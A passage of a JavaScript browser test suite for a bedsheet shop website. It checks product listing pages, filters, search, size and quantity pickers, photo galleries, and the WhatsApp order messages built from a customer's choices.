      check(label + ', ' + name + ': it leads to that range in the shop', url.pathname === '/shop/' && url.hash === '#range-' + range.id && name.length > 3, link.getAttribute('href'));
    });
    info('rangesWithDesigns', withDesigns.length);
  }

  // The size buttons on the page of a design that comes in sizes.
  function checkPicker(rootNode, product, label) {
    var order = rootNode.querySelector('[data-order]');
    var price = rootNode.querySelector('[data-price]');
    var pack = rootNode.querySelector('[data-pack]');
    var address = pageAddress(product);

    equal(label + ': order message before a size is chosen', messageOf(order.href), orderText(product, null, { url: address }));
    equal(label + ': price before a size is chosen', text(price), priceLabel(product, null));
    equal(label + ': pack line before a size is chosen', text(pack), NO_SIZE);
    check(label + ': the order link goes to the shop\'s WhatsApp', isShopLink(order.href), order.href.slice(0, 90));
    equal(label + ': four sizes to choose from', all('.chip input', rootNode).map(function (input) { return input.value; }).join(','), 'single,double,king,superking');
    check(label + ': no size is chosen in advance', !rootNode.querySelector('.chip input:checked'));

    MZ.sizes.forEach(function (size) {
      var input = rootNode.querySelector('.chip input[value="' + size.id + '"]');
      input.click();
      var where = label + ', ' + size.name;
      equal(where + ': order message', messageOf(order.href), orderText(product, size, { url: address }));
      equal(where + ': price', text(price), priceLabel(product, size));
      equal(where + ': pack line', text(pack), 'In the pack: ' + size.pack + '. Flat sheet ' + size.sheet.replace(' x ', ' \u00d7 ') + '.');
      check(where + ': the link still goes to the shop\'s WhatsApp', isShopLink(order.href));
      var chip = input.closest('.chip');
      var tap = chip.getBoundingClientRect();
      check(where + ': the size button is big enough to tap (44px high)', tap.height >= 44 && tap.width >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    });
  }

  // The quantity buttons and box on a design's page, and the message that follows them.
  function checkQuantity(rootNode, product, size, label) {
    var order = rootNode.querySelector('[data-order]');
    var field = rootNode.querySelector('[data-qty]');
    var less = rootNode.querySelector('[data-step="-1"]');
    var more = rootNode.querySelector('[data-step="1"]');
    var address = pageAddress(product);
    if (!check(label + ': there is a quantity box with a button on each side', !!field && !!less && !!more && !!nameOf(field) && !!nameOf(less) && !!nameOf(more))) return;

    var state = function () { return field.value + ' | ' + messageOf(order.href); };
    var want = function (shownValue, quantity) { return shownValue + ' | ' + orderText(product, size, { quantity: quantity, url: address }); };
    var type = function (value) { field.value = value; field.dispatchEvent(new Event('input', { bubbles: true })); };
    var leave = function () { field.dispatchEvent(new Event('change', { bubbles: true })); };

    equal(label + ': the quantity starts at 1, and one of something is not spelled out in the message', state(), want('1', 0));
    more.click();
    equal(label + ': "one more" makes it 2, and the message gives the quantity and the price of each', state(), want('2', 2));
    more.click();
    less.click();
    equal(label + ': up one and down one comes back to 2', state(), want('2', 2));
    less.click();
    less.click();
    less.click();
    equal(label + ': "one less" stops at 1', state(), want('1', 0));
    type('5');
    equal(label + ': a typed quantity is used straight away', state(), want('5', 5));
    type('500');
    equal(label + ': a quantity over 20 is sent as 20', messageOf(order.href), orderText(product, size, { quantity: 20, url: address }));
    leave();
    equal(label + ': and the box is corrected to 20 once it is left', state(), want('20', 20));
    for (var i = 0; i < 3; i++) more.click();
    equal(label + ': "one more" stops at 20', state(), want('20', 20));
    type('');
    equal(label + ': an emptied box counts as 1', messageOf(order.href), orderText(product, size, { url: address }));
    leave();
    equal(label + ': and is filled in again as 1', state(), want('1', 0));
    type('-4');
    leave();
    equal(label + ': a quantity below 1 becomes 1', state(), want('1', 0));
    type('3');

    var shownMessage = rootNode.querySelector('[data-message]');
    equal(label + ': the message shown on the page is the one the button sends (the link adds only the page address)', shownMessage ? shownMessage.textContent : '', orderText(product, size, { quantity: 3 }));
    equal(label + ': the round WhatsApp button orders this design too, with the same message', messageOf(doc.querySelector('.float').href), messageOf(order.href));
    [less, more].forEach(function (button) {
      var tap = button.getBoundingClientRect();
      check(label + ': "' + nameOf(button) + '" is big enough to tap (44px)', tap.height >= 44 && tap.width >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    });
  }

  // What the shop page does: every design, range by range, twelve to a page; the list of ranges on the
  // left (the "Range" box on a phone); the search box; and the three filters.
  tests['shop-order'] = async function () {
    var floor = doc.querySelector('.shopfloor');
    var cards = all('.shopfloor .product[data-product]');
    var ids = cards.map(function (card) { return card.getAttribute('data-product'); });
    equal('the shop lists every design', cards.length, MZ.products.length);
    check('and lists each of them once', MZ.products.every(function (product) { return ids.filter(function (id) { return id === product.id; }).length === 1; }), ids.join(', '));
    check('a design goes by its name: no name has a number in it', MZ.products.every(function (product) { return product.name.length > 2 && !/\d/.test(product.name); }), MZ.products.map(function (product) { return product.name; }).join(', '));
    var names = MZ.products.map(function (product) { return product.name; });
    check('no two designs share a name, so a name is enough to tell them apart', names.every(function (name, index) { return names.indexOf(name) === index; }), names.join(', '));

    var header = doc.querySelector('.site-header');
    var sections = all('.shopfloor .range');
    var links = all('.shopnav__list a');
    var pick = $('range-pick');
    var search = $('shop-search');
    var status = $('shop-status');
    var pager = $('shop-pages');
    var filters = { colour: $('filter-colour'), bed: $('filter-bed'), price: $('filter-price') };
    var filterBox = $('shop-filters');
    var more = $('shop-more');
    var clear = $('shop-clear');
    var empty = $('shop-empty');
    var emptyText = $('shop-empty-text');
    var everyRange = $('shop-every-range');
    var startAgain = $('shop-start-again');
    var wide = innerWidth >= 900;
    var PER = 12;
    var SPARE = 3;
    if (!check('the shop has its list of ranges, its search box, its filters and its page buttons',
      !!floor && !!pick && !!search && !!status && !!pager && !!filters.colour && !!filters.bed && !!filters.price && !!filterBox && !!more && !!clear && !!empty && !!emptyText && !!everyRange && !!startAgain && links.length > 1)) return;

    var idOf = function (card) { return card.getAttribute('data-product'); };
    var marked = function () { return links.filter(function (link) { return link.getAttribute('aria-current') === 'true'; }); };
    // The cards the script has switched on (read straight away, without waiting for anything to finish moving).
    var showing = function () { return cards.filter(function (card) { return !card.hidden && !card.closest('.range').hidden; }); };
    var same = function (one, other) { return one.length === other.length && one.every(function (item, index) { return item === other[index]; }); };
    var choose = async function (select, value) { select.value = value; select.dispatchEvent(new Event('change', { bubbles: true })); await frames(); };
    var type = async function (words) { search.value = words; search.dispatchEvent(new Event('input', { bubbles: true })); await frames(); };
    var pageButtons = function () { return all('#shop-pages button'); };
    var pagesFor = function (count) {
      var pages = Math.max(1, Math.ceil(count / PER));
      if (pages > 1 && count - (pages - 1) * PER <= SPARE) pages--;
      return pages;
    };
    var sliceFor = function (list, page) {
      var pages = pagesFor(list.length);
      var first = (page - 1) * PER;
      return list.slice(first, page === pages ? list.length : first + PER);
    };
    var statusFor = function (count, page) {
      var pages = pagesFor(count);
      if (!count) return 'No designs found';
      if (pages < 2) return count + (count === 1 ? ' design' : ' designs');
      var first = (page - 1) * PER;
      return 'Showing ' + (first + 1) + ' to ' + (page === pages ? count : first + PER) + ' of ' + count + ' designs';
    };
    // The page should be showing the first page of exactly these cards, and say so above them.
    var expectCards = function (label, want) {
      var first = sliceFor(want, 1);
      var got = showing();
      return check(label, same(got.map(idOf), first.map(idOf)) && text(status) === statusFor(want.length, 1) && pager.hidden === (pagesFor(want.length) < 2),
        'showing ' + (got.map(idOf).join(' ') || 'nothing') + ', "' + text(status) + '"; expected ' + (first.map(idOf).join(' ') || 'nothing') + ', "' + statusFor(want.length, 1) + '"');
    };
    var underHeader = function () { return Math.abs(floor.getBoundingClientRect().top - header.getBoundingClientRect().bottom) < 3; };
    // The words a design can be found by, worked out here in the test from what the page shows.
    var findable = function (card) {
      var section = card.closest('.range');
      return [text(card.querySelector('.product__name')), (card.querySelector('img') || {}).alt || '', text(section.querySelector('h2')), text(card.querySelector('.product__price')), text(section.querySelector('.range__price'))]
        .join(' ').toLowerCase().replace(/(\d),(?=\d)/g, '$1');
    };

    // ----- Twelve designs to a page.
    expectCards('to begin with nothing is chosen: the first page of all the designs is showing', cards);
    check('and "All designs" is the one marked in the list of ranges', marked().length === 1 && marked()[0] === links[0], marked().map(text).join(', '));
    var pages = pagesFor(cards.length);
    var seen = [];
    for (var page = 1; page <= pages; page++) {
      if (page > 1) {
        pageButtons().filter(function (button) { return text(button) === 'Next'; })[0].click();
        await frames();
        check('page ' + page + ': the page button brings the top of the designs up under the header', await until(underHeader, 4000),
          Math.round(floor.getBoundingClientRect().top) + ' against ' + Math.round(header.getBoundingClientRect().bottom));
      }
      await settled(2000);
      var onPage = showing();
      check('page ' + page + ' of ' + pages + ': shows its designs, in the order of the shop', same(onPage.map(idOf), sliceFor(cards, page).map(idOf)), onPage.map(idOf).join(' '));
      check('page ' + page + ': every card on it can be seen, and no other', cards.every(function (card) { return shown(card) === (onPage.indexOf(card) >= 0); }));
      equal('page ' + page + ': the line above the designs says which are showing', text(status), statusFor(cards.length, page));
      check('page ' + page + ': a range has its heading only when one of its designs is on the page', sections.every(function (section) {
        return section.hidden === !all('.product', section).some(function (card) { return !card.hidden; });
      }));
      onPage.forEach(function (card) { checkCard(card, 'shop'); });
      seen = seen.concat(onPage.map(idOf));
      if (pages > 1) {
        var buttons = pageButtons();
        var numbers = [];
        for (var n = 1; n <= pages; n++) numbers.push(String(n));
        var current = buttons.filter(function (button) { return button.getAttribute('aria-current') === 'page'; });
        equal('page ' + page + ': the buttons are Previous, a number for each page, and Next', buttons.map(text).join(' '), ['Previous'].concat(numbers, ['Next']).join(' '));
        check('page ' + page + ': its own number is marked; Previous is off on the first page and Next on the last',
          current.length === 1 && text(current[0]) === String(page) && buttons[0].disabled === (page === 1) && buttons[buttons.length - 1].disabled === (page === pages));
        check('page ' + page + ': every page button is big enough to tap (44px) and says what it does', buttons.every(function (button) {
          var box = button.getBoundingClientRect();
          return box.width >= 44 && box.height >= 44 && /^(Previous page|Next page|Page \d+)$/.test(button.getAttribute('aria-label') || '');
        }));
      }
    }
    check('going through the pages shows every design, once, in the order of the shop', same(seen, ids), seen.join(' '));
    if (pages > 1) {
      check('no page is left with only a design or two: a short last page is joined to the one before', sliceFor(cards, pages).length > SPARE, sliceFor(cards, pages).length + ' on the last page');
      pageButtons().filter(function (button) { return text(button) === '1'; })[0].click();
      await frames();
      expectCards('the button "1" goes back to the first page', cards);
    } else {
      check('with one page of designs there are no page buttons', pager.hidden && pageButtons().length === 0);
    }

    // ----- The designs are laid out range by range, each range under its own heading with its price.
    var filled = MZ.ranges.filter(function (range) { return MZ.products.some(function (product) { return product.range === range.id; }); });
    equal('one part of the shop for each range, in the order of the price list', sections.map(function (section) { return section.id; }).join(' '), filled.map(function (range) { return 'range-' + range.id; }).join(' '));
    sections.forEach(function (section) {
      var range = byId(MZ.ranges, section.id.replace(/^range-/, ''));
      var title = text(section.querySelector('h2'));
      if (!range) return;
      var inside = all('.product[data-product]', section).map(function (card) { return byId(MZ.products, card.getAttribute('data-product')); });
      check(title + ': every design under this heading belongs to this range', inside.length > 0 && inside.every(function (product) { return !!product && product.range === range.id; }) &&
        inside.length === MZ.products.filter(function (product) { return product.range === range.id; }).length, inside.length + ' cards');
      equal(title + ': the price beside the heading is the price of its designs', text(section.querySelector('.range__price')), rangeLabel(range));
      check(title + ': the heading names the part for screen readers', section.getAttribute('aria-labelledby') === (section.querySelector('h2') || {}).id && title.length > 3);
    });

    // ----- The list of ranges on the left; on a phone, the "Range" box.
    equal('the list offers "All designs" and then each range, in the same order', links.map(function (link) { return link.getAttribute('href'); }).join(' '),
      ['#' + floor.id].concat(sections.map(function (section) { return '#' + section.id; })).join(' '));
    equal('the "Range" box offers the same', all('option', pick).map(function (option) { return option.value || 'all'; }).join(' '), ['all'].concat(sections.map(function (section) { return section.id; })).join(' '));
    check('there is no strip of range names across the top of the shop', !doc.querySelector('.rangebar') && getComputedStyle(doc.querySelector('.shopnav')).position !== 'fixed');
    var navBox = doc.querySelector('.shopnav').getBoundingClientRect();
    var resultsBox = doc.querySelector('.shopfloor__results').getBoundingClientRect();
    if (wide) {
      check('on a wide screen the list stands to the left of the designs', links.every(shown) && navBox.width >= 180 && navBox.right <= resultsBox.left, Math.round(navBox.left) + ' to ' + Math.round(navBox.right) + ', designs from ' + Math.round(resultsBox.left));
      check('and the "Range" box, which is for phones, is not showing', !shown(pick));
      check('every line of the list is big enough to tap (44px)', links.every(function (link) { return link.getBoundingClientRect().height >= 44; }));
    } else {
      check('on a phone the list has no room beside the designs, so the "Range" box stands above them', !links.some(shown) && shown(pick) && pick.getBoundingClientRect().height >= 44);
    }

    var wrongCards = [];
    var wrongMark = [];
    var wrongAddress = [];
    var outOfSight = [];
    for (var i = 0; i < sections.length; i++) {
      var section = sections[i];
      var own = all('.product[data-product]', section);
      // On a wide screen the visitor has scrolled down the designs, with the list still beside them.
      jump(floor.getBoundingClientRect().top + window.scrollY - header.getBoundingClientRect().height + (wide ? 420 : 0));
      await frames();
      if (wide) links[i + 1].click(); else await choose(pick, section.id);
      await frames();
      if (wide) await until(underHeader, 4000);
      await settled(2000);
      var got = showing();
      if (!same(got.map(idOf), sliceFor(own, 1).map(idOf)) || !sections.every(function (other) { return other.hidden === (other !== section); }) || text(status) !== statusFor(own.length, 1)) {
        wrongCards.push(text(section.querySelector('h2')) + ' (showing ' + got.map(idOf).join(' ') + ', "' + text(status) + '")');
      }
      if (marked().length !== 1 || marked()[0] !== links[i + 1] || pick.value !== section.id) wrongMark.push(text(links[i + 1]) + ' (marked: ' + (marked().map(text).join(', ') || 'none') + '; box: ' + pick.value + ')');
      if (location.hash !== '#' + section.id) wrongAddress.push(section.id + ' (address ends ' + (location.hash || 'with nothing') + ')');
      var headingTop = section.querySelector('h2').getBoundingClientRect().top;
      if (!got.every(shown) || headingTop < header.getBoundingClientRect().bottom - 1 || headingTop > innerHeight - 40) outOfSight.push(text(section.querySelector('h2')) + ' (heading at ' + Math.round(headingTop) + ' of ' + innerHeight + ')');
    }
    check('choosing a range shows the designs of that range and no others, and says how many', wrongCards.length === 0, wrongCards.join(' | '));
    check('the chosen range is the one marked in the list, and the one the "Range" box shows', wrongMark.length === 0, wrongMark.join(' | '));
    check('the page address keeps the range (shop/#range-...), so it can be come back to and shared', wrongAddress.length === 0, wrongAddress.join(' | '));
    check('the chosen range is brought into sight, with its heading clear of the header', outOfSight.length === 0, outOfSight.join(' | '));
    if (wide) {
      var navNow = doc.querySelector('.shopnav').getBoundingClientRect();
      check('the list of ranges stays in sight beside the designs', navNow.top >= header.getBoundingClientRect().bottom - 1 && navNow.top < innerHeight / 2 && links.every(onTop), 'list at ' + Math.round(navNow.top));
      links[0].click();
    } else {
      await choose(pick, '');
    }
    await frames();
    expectCards('"All designs" shows every range again', cards);
    check('and the range is gone from the page address', location.hash === '' && marked().length === 1 && marked()[0] === links[0], location.hash);

    // ----- The search box.
    var lone = cards.filter(function (card) {
      var words = text(card.querySelector('.product__name')).toLowerCase().split(' ');
      return cards.filter(function (other) { var hay = findable(other); return words.every(function (word) { return hay.indexOf(word) >= 0; }); }).length === 1;
    })[0];
    if (check('at least one design has a name that no other design can be mistaken for (the search is tried with it)', !!lone)) {
      var loneName = text(lone.querySelector('.product__name'));
      await type('  ' + loneName.toUpperCase().replace(/ /g, '   ') + ' ');
      expectCards('typing a design\'s name finds that design, however it is typed', [lone]);
      var counts = links.map(function (link) { return parseInt(text(link.querySelector('.shopnav__count')), 10); });
      check('the list of ranges counts what was found: one design, in its own range', counts[0] === 1 && links.every(function (link, index) {
        return index === 0 || counts[index] === (lone.closest('.range').id === link.getAttribute('href').slice(1) ? 1 : 0);
      }), counts.join(' '));
      check('the "Range" box counts the same', all('option', pick).every(function (option, index) { return text(option).slice(-3) === '(' + counts[index] + ')'; }), all('option', pick).map(text).join(' | '));
      check('a button to clear the search has appeared', shown(clear) && text(clear) === 'Clear search and filters');
      check('the words searched are kept for a visitor who comes back to the page', !!history.state && !!history.state.shop && history.state.shop.query === search.value);

      // The same words inside a range that does not have the design.
      var elsewhere = sections.filter(function (section) { return section !== lone.closest('.range'); })[0];
      if (elsewhere) {
        await choose(pick, elsewhere.id);
        check('a search inside a range that has no such design shows nothing, and says the design is in another range',
          showing().length === 0 && shown(empty) && shown(everyRange) && text(emptyText) === 'No design in this range matches "' + search.value.trim().replace(/\s+/g, ' ') + '". 1 design does in the other ranges.', text(emptyText));
        everyRange.click();
        await frames();
        expectCards('"Look in every range" finds it', [lone]);
        check('and goes back to all the ranges', location.hash === '' && pick.value === '');
      }
    }
    await type('zzzz');
    check('a search for words no design has shows no design, and says so', showing().length === 0 && shown(empty) && text(emptyText) === 'No design matches "zzzz".' && text(status) === 'No designs found' && !shown(everyRange) && pager.hidden, text(emptyText) + ' | ' + text(status));
    check('with a way to ask the shop on WhatsApp', all('a[data-wa="shop-search"]', empty).length === 1 && isShopLink(empty.querySelector('a[data-wa]').href) && shown(empty.querySelector('a[data-wa]')));
    startAgain.click();
    await frames();
    expectCards('"Clear search and filters" brings every design back', cards);
    check('and empties the search box', search.value === '' && !shown(empty) && !shown(clear));
    var digits = String(Math.min.apply(null, cards.map(function (card) { return +card.getAttribute('data-lowest') || Infinity; })));
    if (isFinite(+digits)) {
      await type(digits);
      expectCards('typing a price as plain digits (' + digits + ') finds the designs at that price', cards.filter(function (card) { return (' ' + findable(card).replace(/[^a-z0-9]+/g, ' ')).indexOf(' ' + digits) >= 0; }));
      await type('');
    }

    // ----- The three filters: colour, bed size, price.
    var sizeIds = MZ.sizes.map(function (size) { return size.id; });
    var lowest = function (card) { var set = pricesOf(byId(MZ.products, idOf(card))); return set.length ? Math.min.apply(null, set) : 0; };
    check('every card says what the filters go by: its main colour, the bed sizes it is made for and its lowest price', cards.every(function (card) {
      var beds = (card.getAttribute('data-beds') || '').split(' ').filter(Boolean);
      var product = byId(MZ.products, idOf(card));
      return !!card.getAttribute('data-colour') && beds.length > 0 && beds.every(function (bed) { return sizeIds.indexOf(bed) >= 0; }) &&
        (!product.sized || same(beds, sizeIds)) && (+card.getAttribute('data-lowest') || 0) === lowest(card);
    }), cards.filter(function (card) { return !card.getAttribute('data-colour'); }).map(idOf).join(' '));
    if (innerWidth >= 700) {
      check('the three filters stand in a row with the search box, always in sight', !shown(more) && [filters.colour, filters.bed, filters.price, search].every(shown));
    } else {
      check('on a phone the filters are put away behind a "Filters" button', shown(more) && text(more) === 'Filters' && more.getAttribute('aria-expanded') === 'false' && ![filters.colour, filters.bed, filters.price].some(shown));
      more.click();
      await frames();
      check('which opens them, and says that it has', more.getAttribute('aria-expanded') === 'true' && [filters.colour, filters.bed, filters.price].every(shown) && doc.documentElement.scrollWidth <= doc.documentElement.clientWidth);
    }
    check('each filter box is big enough to tap (44px) and has a name for screen readers', [search, pick, filters.colour, filters.bed, filters.price].every(function (box) {
      return (!shown(box) || box.getBoundingClientRect().height >= 44) && nameOf(box).length > 3;
    }), [search, pick, filters.colour, filters.bed, filters.price].map(nameOf).join(' | '));

    var colourList = [];
    cards.forEach(function (card) { var colour = card.getAttribute('data-colour'); if (colourList.indexOf(colour) < 0) colourList.push(colour); });
    var colourOptions = all('option', filters.colour);
    check('the colour filter offers "Any colour" and then every colour a design has, and no other', text(colourOptions[0]) === 'Any colour' && colourOptions[0].value === '' &&
      same(colourOptions.slice(1).map(function (option) { return option.value; }).sort(), colourList.slice().sort()), colourOptions.map(text).join(', '));
    for (var c = 1; c < colourOptions.length; c++) {
      await choose(filters.colour, colourOptions[c].value);
      expectCards('colour "' + colourOptions[c].value + '": shows the designs of that colour and no others', cards.filter(function (card) { return card.getAttribute('data-colour') === colourOptions[c].value; }));
    }
    await choose(filters.colour, '');

    var bedOptions = all('option', filters.bed);
    var bedsUsed = MZ.sizes.filter(function (size) { return cards.some(function (card) { return (' ' + card.getAttribute('data-beds') + ' ').indexOf(' ' + size.id + ' ') >= 0; }); });
    equal('the bed size filter offers "Any bed size" and then the shop\'s sizes', bedOptions.map(text).join(' | '), ['Any bed size'].concat(bedsUsed.map(function (size) { return size.name; })).join(' | '));
    for (var s = 1; s < bedOptions.length; s++) {
      await choose(filters.bed, bedOptions[s].value);
      expectCards('bed size "' + text(bedOptions[s]) + '": shows the designs made for that bed and no others', cards.filter(function (card) { return (' ' + card.getAttribute('data-beds') + ' ').indexOf(' ' + bedOptions[s].value + ' ') >= 0; }));
    }
    await choose(filters.bed, '');

    var steps = [];
    cards.forEach(function (card) { var amount = +card.getAttribute('data-lowest'); if (amount && steps.indexOf(amount) < 0) steps.push(amount); });
    steps.sort(function (one, other) { return one - other; });
    var priceOptions = all('option', filters.price);
    equal('the price filter offers "Any price" and then "Up to" each price a design starts at, except the highest', priceOptions.map(text).join(' | '),
      ['Any price'].concat(steps.slice(0, -1).map(function (amount) { return 'Up to ' + rupees(amount); })).join(' | '));
    for (var p = 1; p < priceOptions.length; p++) {
      await choose(filters.price, priceOptions[p].value);
      expectCards('price "' + text(priceOptions[p]) + '": shows the designs at that price or less and no others', cards.filter(function (card) { var amount = +card.getAttribute('data-lowest'); return amount > 0 && amount <= +priceOptions[p].value; }));
    }
    await choose(filters.price, '');

    // The filters, the search and the range all work together.
    var sample = cards[0];
    var sampleBed = sample.getAttribute('data-beds').split(' ')[0];
    var cap = priceOptions.filter(function (option) { return +option.value >= +sample.getAttribute('data-lowest'); })[0];
    await choose(filters.colour, sample.getAttribute('data-colour'));
    await choose(filters.bed, sampleBed);
    if (cap) await choose(filters.price, cap.value);
    var together = cards.filter(function (card) {
      return card.getAttribute('data-colour') === sample.getAttribute('data-colour') && (' ' + card.getAttribute('data-beds') + ' ').indexOf(' ' + sampleBed + ' ') >= 0 &&
        (!cap || (+card.getAttribute('data-lowest') > 0 && +card.getAttribute('data-lowest') <= +cap.value));
    });
    expectCards('a colour, a bed size and a price together show only the designs that pass all three', together);
    check('the design they were taken from is among them', together.indexOf(sample) >= 0);
    if (innerWidth < 700) equal('on a phone the "Filters" button counts the filters that are on', text(more), 'Filters (' + (cap ? 3 : 2) + ')');
    check('the filters are kept for a visitor who comes back to the page', !!history.state && !!history.state.shop && history.state.shop.colour === filters.colour.value && history.state.shop.bed === sampleBed &&
      history.state.shop.price === (cap ? cap.value : '') && history.state.shop.page === 1, JSON.stringify(history.state));
    var inRange = together.filter(function (card) { return card.closest('.range') === sample.closest('.range'); });
    await choose(pick, sample.closest('.range').id);
    expectCards('and with a range chosen as well, only the designs of that range', inRange);
    await choose(pick, '');
    var nothing = null;
    colourOptions.slice(1).forEach(function (colour) {
      priceOptions.slice(1).forEach(function (price) {
        if (!nothing && !cards.some(function (card) { return card.getAttribute('data-colour') === colour.value && +card.getAttribute('data-lowest') > 0 && +card.getAttribute('data-lowest') <= +price.value; })) nothing = [colour.value, price.value];
      });
    });
    if (nothing) {
      await choose(filters.bed, '');
      await choose(filters.colour, nothing[0]);
      await choose(filters.price, nothing[1]);
      check('filters that leave no design say so', showing().length === 0 && shown(empty) && text(emptyText) === 'No design matches these filters.' && !shown(everyRange), text(emptyText));
    }
    check('"Clear search and filters" is showing while a filter is on', shown(clear));
    clear.click();
    await frames();
    expectCards('and puts every design back', cards);
    check('with every filter back at "any"', filters.colour.value === '' && filters.bed.value === '' && filters.price.value === '' && search.value === '' && !shown(clear) &&
      (innerWidth >= 700 || text(more) === 'Filters'));

    // ----- A link from another page names a range in the address (shop/#range-...).
    var named = sections[sections.length - 1];
    location.hash = '#' + named.id;
    await until(function () { return sections.every(function (section) { return section.hidden === (section !== named); }); }, 3000);
    check('an address that names a range opens the shop at that range', sections.every(function (section) { return section.hidden === (section !== named); }) && marked().length === 1 && marked()[0] === links[links.length - 1]);
    if (window.CSS && CSS.supports && CSS.supports('selector(:has(*))')) {
      // What the page looks like before the script has started: the style sheet alone hides the other ranges.
      floor.classList.remove('is-live');
      sections.forEach(function (section) { section.hidden = false; });
      check('and shows that range alone from the first drawing, before the script has started', getComputedStyle(named).display !== 'none' &&
        sections.every(function (section) { return section === named || getComputedStyle(section).display === 'none'; }));
      floor.classList.add('is-live');
    }
    await choose(pick, '');
    expectCards('choosing "All designs" from there shows every range again', cards);
    check('the page itself never scrolls sideways', doc.documentElement.scrollWidth <= doc.documentElement.clientWidth && window.scrollX === 0);
    jump(0);
    await frames();

    // The exact wording a customer sends, written out in full.
    var lilac = byId(MZ.products, 'pc-01');
    if (lilac && lilac.name === 'Lilac Clover' && lilac.price === 2500 && MZ.messages.orderIntro === 'Assalam o Alaikum! I would like to order:') {
      var expected = 'Assalam o Alaikum! I would like to order:\n\nDesign: Lilac Clover\nItem: Pure Cotton double bedsheet\nPrice: Rs. 2,500';
      if (on.live) expected += '\n\nhttps://www.example.com/shop/lilac-clover-pure-cotton-double-bedsheet/';
      equal('the full order message for Lilac Clover, written out', messageOf(cards[ids.indexOf('pc-01')].querySelector('[data-order]').href), expected);
    }

    if (on.priced) {
      // Prices written out, so the format is checked against fixed text and not against the same sum.
      var priceOn = function (id) { return text(cards[ids.indexOf(id)].querySelector('[data-price]')); };
      equal('test prices: a design priced in every size shows its lowest price', priceOn('design-1047'), 'From Rs. 3,500');
      equal('test prices: a design with one price for every size shows that price', priceOn('design-1050'), 'Rs. 4,000');
      equal('test prices: a design with only one size priced says "From"', priceOn('design-1051'), 'From Rs. 4,200');
      equal('test prices: a design with no price yet says so', priceOn('design-1052'), NO_PRICE);
      equal('test prices: the printed sets are headed with their lowest price', text(doc.querySelector('#range-printed-sets .range__price')), 'from Rs. 3,500');
    } else {
      var stray = strayAmounts();
      check('every price on the page is one set in the shop data (none is invented)', stray.length === 0, stray.join(', '));
    }
  };

  function info(name, value) { out.info[name] = value; }

  tests['product-page'] = async function () {
    var rootNode = doc.querySelector('.pd[data-product]');
    var product = byId(MZ.products, rootNode.getAttribute('data-product'));
    var range = rangeOf(product);
    var label = product.name;
    var order = rootNode.querySelector('[data-order]');
    var address = pageAddress(product);

    equal('the heading starts with the name of the design', text(doc.querySelector('h1')).indexOf(product.name), 0);
    var rangeLink = rootNode.querySelector('.pd__range a');
    check('the page says which range the design is from, and leads back to it in the shop', !!rangeLink && text(rangeLink).length > 3 &&
      new URL(rangeLink.href).pathname === '/shop/' && new URL(rangeLink.href).hash === '#range-' + range.id && (await lookUp('/shop/')).ids.indexOf('range-' + range.id) >= 0, rangeLink ? rangeLink.getAttribute('href') : 'no link');
    equal('the breadcrumb ends with the name of the design', text(doc.querySelector('.crumbs [aria-current="page"]')), product.name);

    // Photos. Most designs have one; a design with more has small pictures to change between them.
    var slides = all('[data-slide]', rootNode);
    var thumbs = all('.pd__thumb', rootNode);
    check('at least one photo', slides.length >= 1, slides.length);
    equal('small pictures are offered only when there is more than one photo', thumbs.length, slides.length > 1 ? slides.length : 0);
    var showing = function () { return slides.map(function (slide) { return shown(slide.querySelector('img')) ? '1' : '0'; }).join(''); };
    equal('only the first photo shows to begin with', showing(), '1' + new Array(slides.length).join('0'));
    var first = slides[0].querySelector('img');
    await until(function () { return first.complete && first.naturalWidth > 0; }, 5000);
    check('the first photo loads, and is not held back', first.complete && first.naturalWidth > 0 && first.getAttribute('loading') !== 'lazy', first.currentSrc);
    check('the photo is described for people who cannot see it', (first.getAttribute('alt') || '').indexOf(product.name) >= 0 && first.alt.length > product.name.length + 10, first.alt);
    var sequence = [];
    for (var i = 1; i < thumbs.length; i++) sequence.push(i);
    if (thumbs.length) sequence.push(0);
    for (var s = 0; s < sequence.length; s++) {
      var index = sequence[s];
      thumbs[index].click();
      var picture = slides[index].querySelector('img');
      await until(function () { return picture.complete && picture.naturalWidth > 0; }, 5000);
      await settled(1500);
      var want = slides.map(function (slide, position) { return position === index ? '1' : '0'; }).join('');
      equal('pressing small picture ' + (index + 1) + ' shows photo ' + (index + 1) + ' and hides the others', showing(), want);
      check('photo ' + (index + 1) + ' loads', picture.complete && picture.naturalWidth > 0, picture.currentSrc);
      equal('small picture ' + (index + 1) + ' is marked as the current one', thumbs.map(function (thumb) { return thumb.getAttribute('aria-current'); }).join(','), thumbs.map(function (thumb, position) { return position === index ? 'true' : 'false'; }).join(','));
      var tap = thumbs[index].getBoundingClientRect();
      check('small picture ' + (index + 1) + ' is big enough to tap', tap.width >= 44 && tap.height >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    }

    // Choosing and ordering
    check('the order button says "Order on WhatsApp" and goes to the shop\'s WhatsApp', !!order && text(order) === 'Order on WhatsApp' && isShopLink(order.href) && order.getAttribute('data-wa') === 'product-page');
    var chosen = null;
    if (product.sized) {
      checkPicker(rootNode, product, label);
      chosen = MZ.sizes[MZ.sizes.length - 1];   // the size the picker was left on
      var rows = all('.pd__details tbody tr').map(function (row) { return all('th, td', row).map(text).join(' / '); });
      equal('the size table', rows.join(' | '), MZ.sizes.map(function (size) { return size.name + ' / ' + size.sheet.replace(' x ', ' \u00d7 ') + ' / ' + size.pack; }).join(' | '));
    } else {
      equal(label + ': the price', text(rootNode.querySelector('[data-price]')), priceLabel(product, null));
      check(label + ': one price and one size, so there are no size buttons and no size table', all('.chip, [data-pack], .pd__details table', rootNode).length === 0);
      equal(label + ': order message', messageOf(order.href), orderText(product, null, { url: address }));
      var packLine = rootNode.querySelector('.pd__pack');
      check(label + ': what is in the pack is said in one plain line, or left out when it is not known', !packLine || /^In the pack: .{8,}\.$/.test(text(packLine)), packLine ? text(packLine) : '');
      check(label + ': the page offers a way to ask for measurements', all('.pd__details a', rootNode).some(function (link) { return isShopLink(link.href) && messageOf(link.href) === MZ.messages.general; }));
    }
    checkQuantity(rootNode, product, chosen, label);

    // The message as the customer will send it
    var bubble = rootNode.querySelector('.chat');
    check('the message is shown before it is sent, and says which number it goes to', shown(bubble) && text(bubble.querySelector('.chat__title')).indexOf(MZ.whatsappDisplay) >= 0 && shown(rootNode.querySelector('[data-message]')));
    var card = rootNode.querySelector('.chat__card');
    if (on.live) {
      var preview = card ? card.querySelector('img') : null;
      if (preview) {
        preview.scrollIntoView({ block: 'center', behavior: 'instant' });
        await until(function () { return preview.complete && preview.naturalWidth > 0; }, 5000);
      }
